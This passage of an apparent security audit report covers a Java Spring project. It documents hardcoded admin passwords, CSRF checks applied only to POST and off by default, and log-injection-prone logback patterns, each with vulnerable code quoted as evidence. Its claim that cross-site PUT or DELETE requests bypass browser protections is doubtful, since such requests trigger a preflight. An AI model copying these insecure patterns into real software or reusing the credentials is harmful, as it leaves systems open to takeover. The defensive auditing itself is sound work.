- **Explanation**: The security configuration ships with two statically defined accounts, including an `admin` account with the `ADMIN` role, whose passwords are hardcoded in source code (`joychou123`, `admin123`). Anyone with read access to the repository, a leaked artifact, or a decompiled JAR can authenticate as `admin` and gain full administrative functionality. In addition, the passwords are stored/compared in clear text (no `PasswordEncoder` is registered), so they are recoverable verbatim from the code and from memory dumps. Credentials should come from a secret store/external configuration and be encoded with a bcrypt/argon2 `PasswordEncoder`.

### [MEDIUM] CSRF protection only enforced for the POST method, leaving other state-changing verbs unprotected
- **File**: `src/main/java/org/joychou/security/WebSecurityConfig.java:42`
- **CWE**: CWE-352
- **Evidence**:
```java
    @Value("${joychou.security.csrf.method}")
    private String[] csrfMethod = {"POST"};

    private RequestMatcher csrfRequestMatcher = new RequestMatcher() {

        @Override
        public boolean matches(HttpServletRequest request) {

            // 配置需要CSRF校验的请求方式，
            HashSet<String> allowedMethods = new HashSet<>(Arrays.asList(csrfMethod));
            // return false表示不校验csrf
            if (!csrfEnabled) {
                return false;
            }
            return allowedMethods.contains(request.getMethod());
        }

    };
```
- **Explanation**: The custom `csrfRequestMatcher` restricts CSRF token validation to the methods listed in `joychou.security.csrf.method`, which defaults to `POST` only. Any state-changing request performed with `PUT`, `DELETE`, `PATCH` (all of which are typically enabled in REST APIs and are accepted by Spring MVC handlers) bypasses the CSRF check entirely, because `requireCsrfProtectionMatcher` returns `false` for them. An attacker can therefore host a malicious page that issues a cross-site `PUT`/`DELETE` request (e.g. via `fetch` with `credentials: 'include'` and simple CORS-triggering content types) against an authenticated victim's session, modifying or deleting server-side data without a valid CSRF token. Additionally, the `csrfEnabled` flag defaults to `false`, so if the property is absent or set to false the entire application runs without CSRF protection. CSRF validation should apply to all non-idempotent methods (POST, PUT, PATCH, DELETE) and should not be disabled by default.

## src/main/resources/logback-online.xml

### [LOW] Unescaped log message pattern allows log/ANSI-escape injection
- **File**: `src/main/resources/logback-online.xml:5`
- **CWE**: CWE-117
- **Evidence**:
```
<pattern>[%thread] %highlight(%-5level) %cyan(%logger{15}) - %msg %n</pattern>
```
- **Explanation**: The console pattern renders `%msg` verbatim, with no `%replace(%msg, "[\r\n]", "_")` (or equivalent) sanitisation, and `withJansi` is enabled so raw ANSI escape sequences are also interpreted by the terminal. Any attacker-controlled data that reaches a logger (e.g. a username, header, or request parameter echoed into an exception message) can embed `\r\n` sequences to forge additional log lines — making it appear that a different user or a successful action performed the operation — or embed ANSI/control sequences that clear or rewrite previously written log lines in the operator's terminal, hiding evidence of the attack. Impact is limited to log integrity/forensics (and terminal rendering), since no sensitive data is disclosed by this file alone, hence LOW severity.
